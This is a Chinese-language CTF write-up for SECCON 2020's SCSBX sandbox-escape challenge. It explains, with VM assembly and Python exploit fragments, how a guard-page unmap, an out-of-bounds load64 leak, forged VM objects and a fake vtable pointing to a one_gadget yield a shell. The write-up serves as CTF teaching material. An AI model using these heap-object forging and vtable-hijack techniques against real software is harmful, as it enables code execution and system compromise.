# SCSBX:Escape Writeup

## 题目信息
- 比赛：SECCON Online CTF 2020 2020
- 类别：misc, sandbox
- 分值：None
- 作者：None

## 解题思路

SCSBX 是一个自研的 32 位栈式虚拟机（SCArch-32）。`scsbx` 这个二进制同时被 `sandbox/scsbx_escape` 和 `reversing/scsbx_reversing` 两个题目复用，并且作者开源了 VM 源码（`reversing/scsbx_reversing/files/src/`）。理解 `main.cpp` 与 `scsbx.{hpp,cpp}` 是破题的关键。

### 内存布局与"愚蠢的内存布局"

`main.cpp` 中，宿主把 VM 实例分配在 32 位地址空间正上方：

```cpp
void *mem = mmap((void*)0x100000000, 0x1000, PROT_READ | PROT_WRITE, ...);
SCSBX *sbx = new (mem) SCSBX(code, size);
```

`SCSBX` 的构造函数里把用户可用的几段内存记录在一个 `std::vector<std::pair<u64,u32>> memmap` 白名单里：

```cpp
stack = (u32*)mmap((void*)0xfffe0000, 0x10000, RW, ...);   // 栈 0xfffe0000~0xffff0000
code  = (u8*)mmap((void*)0x55540000, ..., READ, ...);       // 代码 0x55540000
memmap.push_back({0xffff0000, 0x100000000 - 0xffff0000});   // "守卫页"
```

布局如下，VM 的 C++ 对象（vtable、memmap 白名单、pc、code 指针、stack 指针、top 等）就紧贴在 `0xffffffff` 之上：

```
0xfffe0000  栈 (RW)
0xffff0000  守卫页 (NOACCESS)   <-- 用户态 ^^^
0xffffffff  SCSBX C++ 实例       <-- VM 态 vvv (0x100000000)
```

设计者认为"用户只能用 32 位地址，永远摸不到 0x100000000 处的实例"——这正是 flag 里 `s1lly_m3m0ry_l4y0ut` 嘲讽的点。

### 几个"小失误"叠加成 WIN

VM 的访存校验函数有两个，且不一致：

```cpp
void __assert_address_valid(u64 address)      { /* 只校验 address 落在某段 */ }
void __assert_range_valid(u64 address, u64 size){ /* 校验 address+size < 段尾 */ }
```

而 `__mem_load64` / `__mem_store32` 只调用 **只看基地址** 的 `__assert_address_valid`：

```cpp
void __mem_load64() {
  u64 address = (u64)__stack_pop();
  __assert_address_valid(address);          // 不校验 address+4
  __stack_push(*(u32*)(address + 4));
  __stack_push(*(u32*)address);
}
```

同时 `sys_unmap` / `sys_map` 把白名单 `memmap` 完全交给用户摆布：

```cpp
void __sys_unmap() { ... memmap.erase(itr); munmap(...); }   // 能删守卫页
void __sys_map()   { ... memmap.push_back({address, size}); } // 能贴着实例建 RW 段
```

于是 escape.S 这几行就完成了"撕开守卫页 + 在实例门口铺一块 RW":

```
push 0xffff0000
sys_unmap                 ;; 删掉守卫页白名单项
push 0x0000ffff
push 0xffff0000
sys_map                   ;; 在 0xffff0000 处建 RW 段（mmap 向上对齐到 0x10000，正好顶到 0x100000000）
```

### 第一步：泄露 PIE 基址

实例对象的头 8 字节就是 vtable 指针。`load64` 从 `0xfffffffe` 取数：基地址 `0xfffffffe` 在新建的 RW 段内，校验通过；但它不校验 `address+4..+7`，于是越界读到 `0x100000002`，正好落在 vtable 指针上：

```
push 0xfffffffe
load64                    ;; 跨界读出 vtable（带 16 位偏移）
push 0xffff0000
store32
push 0xffff0004
store32
push 0x8
push 0xffff0000
sys_write                 ;; 把 vtable 8 字节吐给选手
```

`solve.py` 解码：`proc_base = (u64(recv(8)) >> 16) - 0x203c68`（`>>16` 是因为读了非对齐的 2 字节用户缓冲，剩下的 6 字节才是 vtable 的低位）。PIE 基址到手。

### 第二步：伪造整个 SCSBX 实例

实例被读写在 `0xfffffff0` 处，覆盖整个对象。`solve.py` 拼了一个 84 字节的假实例：

```python
fake_scsbx  = p64(0)*2
fake_scsbx += p64(proc_base + ofs_vtable)   # vtable
fake_scsbx += p64(0xfffff000)                # memmap vector begin/cur/end
fake_scsbx += p64(0xfffff010)
fake_scsbx += p64(0xfffff100)
fake_scsbx += p64(code.find(p32(0xc0b3beef))+3)  # pc
fake_scsbx += p64(0x55540000)               # code
fake_scsbx += p64(proc_base)                # ★stack 指针改指向二进制本体
fake_scsbx += p32(0x1000)+p32(0xf000)       # code_size, capacity
fake_scsbx += p32(0x810a0-1)                 # top（指向 read@GOT 附近）
```

关键就是把 VM 的 `stack` 字段改成 `proc_base`、`top` 改到 GOT 附近。这样 VM 一旦恢复执行，对"栈"的读写实际就是在二进制内存上做——后续 `push 195; dup; store32` 把 `read@GOT` 的值捞到 `0xffff0000`，再 `sys_write` 出去，得到 libc 基址：`libc_base = leak - libc.sym('read')`。

### 第三步：假 vtable → one_gadget

再做一次 `sys_read` 注入第二个假实例，并附上一个假 vtable，其 `__assert_range_valid` 槽位填 one_gadget：

```python
fake_scsbx += p64(libc_base + 0xe6ce9)      # __assert_range_valid -> one_gadget
```

随后 VM 在做一次访存范围校验时，会通过这个假 vtable 发起虚调用，跳进 `one_gadget`，直接 `execve("/bin/sh")`，从而 `cat flag-*.txt`。

整条链：删守卫页 → 贴 RW 段 → `load64` 越界泄露 vtable → 伪造实例把 `stack` 指向二进制 → 借"栈"读泄露 libc GOT → 伪造 vtable 触发 one_gadget → 拿 shell。

## Flag
`***REDACTED***`